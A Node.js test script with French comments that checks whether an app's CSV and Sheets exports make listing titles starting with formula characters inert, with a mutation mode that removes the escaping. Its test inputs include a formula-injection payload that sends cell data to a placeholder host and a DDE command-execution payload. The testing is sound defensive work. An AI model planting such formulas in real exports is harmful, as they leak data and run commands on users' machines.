// ════════════════════════════════════════════════════════════════════════════
//  Exports CSV sans formule (revue stock, 29 déc.) — src/exportDonnees.js `csvDe` / `csvSheets` et src/copieAnnonces.js
//  EXÉCUTÉS : un titre choisi par un autre vendeur qui commence par = + - @ (ou tabulation) sort INERTE (apostrophe devant),
//  dans achats.csv, la feuille Sheets et annonces.csv ; un montant écrit par `nb` (« -12,50 ») reste un nombre.
//  --mutation : `inerte` remplacée par l'identité sur une COPIE ⇒ ce contrôle doit être rouge.
// ════════════════════════════════════════════════════════════════════════════
'use strict';
const fs = require('fs'), path = require('path'), os = require('os');
const { pathToFileURL } = require('url');
const RACINE = path.join(__dirname, '..');
const SRC = path.join(RACINE, 'src');
const PIEGES = ['=HYPERLINK("https://x.example/?d="&C2,"Nike")', '+1+1', '@SUM(A1)', '-2+3', '\tcmd', '=cmd|\' /C calc\'!A0'];

async function juger(dir) {
  const E = await import(pathToFileURL(path.join(dir, 'exportDonnees.js')).href + '?t=' + Math.random());
  const C = await import(pathToFileURL(path.join(dir, 'copieAnnonces.js')).href + '?t=' + Math.random());
  const pb = []; const ok = (c, m) => { if (!c) pb.push(m); };
  const formule = (cel) => /^[=+\-@\t\r]/.test(String(cel).replace(/^"/, '')) && !/^-\d+(?:[.,]\d+)?$/.test(cel);
  for (const t of PIEGES) {
    const csv = E.csvDe([['Titre', 'Prix'], [t, '-12,50']]);
    const l = E.lireCsv(csv)[1];
    ok(l && !formule(l[0]) && l[0] === "'" + t, `csvDe : « ${t} » sort inerte (lu : ${l && l[0]})`);
    ok(l && l[1] === '-12,50', 'csvDe : un montant négatif reste un nombre');
    const sh = E.csvSheets([['Titre', 'Prix'], [t, '-12,50']]).replace(/^\uFEFF/, '').split('\r\n')[1];
    ok(sh && !formule(sh.split(',')[0]) , `csvSheets : « ${t} » sort inerte (${sh})`);
    ok(sh && /-12\.50$/.test(sh), 'csvSheets : un montant négatif reste un nombre');
    const F = C.fichiersCopie({ login: 'x', annonces: [{ id: 1, numero: '', titre: t, prix: 10, devise: 'EUR', etat: 'en ligne', description: t, lien: '', photos: [] }] });
    const csvA = F.fichiers.find((f) => /annonces\.csv$/.test(f.nom));
    const lA = csvA && E.lireCsv(csvA.texte).find((r) => r.length > 2 && r[0] !== 'N°');
    ok(lA && lA[1] === "'" + t && lA[5] === "'" + t, `annonces.csv : titre et description « ${t} » inertes (${lA && lA[1]})`);
  }
  const F = E.feuillesExport({ achats: [{ date: '2026-12-01', compte: 'c', tx: '1', title: '=HYPERLINK("x")', prix: 10 }] });
  const a = F.find((f) => f.nom === 'achats');
  const lu = E.lireCsv(E.csvDe(a.lignes));
  ok(lu.slice(1).every((r) => r.every((c) => !formule(c))), 'achats.csv : aucune cellule ne commence par une formule');
  return pb;
}

(async () => {
  if (process.argv.includes('--mutation')) {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'csvf-'));
    for (const f of fs.readdirSync(SRC)) if (/\.js$/.test(f)) fs.copyFileSync(path.join(SRC, f), path.join(tmp, f));
    const p = path.join(tmp, 'exportDonnees.js');
    const s = fs.readFileSync(p, 'utf8');
    const m = s.replace(/export const inerte = \(s\) => [^\n]*/, 'export const inerte = (s) => s;');
    if (m === s) { console.error('❌ mutation : `inerte` introuvable'); process.exit(1); }
    fs.writeFileSync(p, m);
    const pb = await juger(tmp);
    fs.rmSync(tmp, { recursive: true, force: true });
    if (!pb.length) { console.error('❌ mutation : `inerte` affaiblie et le contrôle reste vert'); process.exit(1); }
    console.log(`✅ mutation : \`inerte\` affaiblie ⇒ ${pb.length} rouge(s)`);
    return;
  }
  const pb = await juger(SRC);
  if (pb.length) { pb.forEach((m) => console.error('❌ ' + m)); console.error(`❌ audit-csv-formules : ${pb.length} rouge(s)`); process.exit(1); }
  console.log('✅ audit-csv-formules : aucun texte ne sort en formule (achats.csv, Sheets, annonces.csv)');
})().catch((e) => { console.error('❌ ' + (e && e.stack || e)); process.exit(1); });
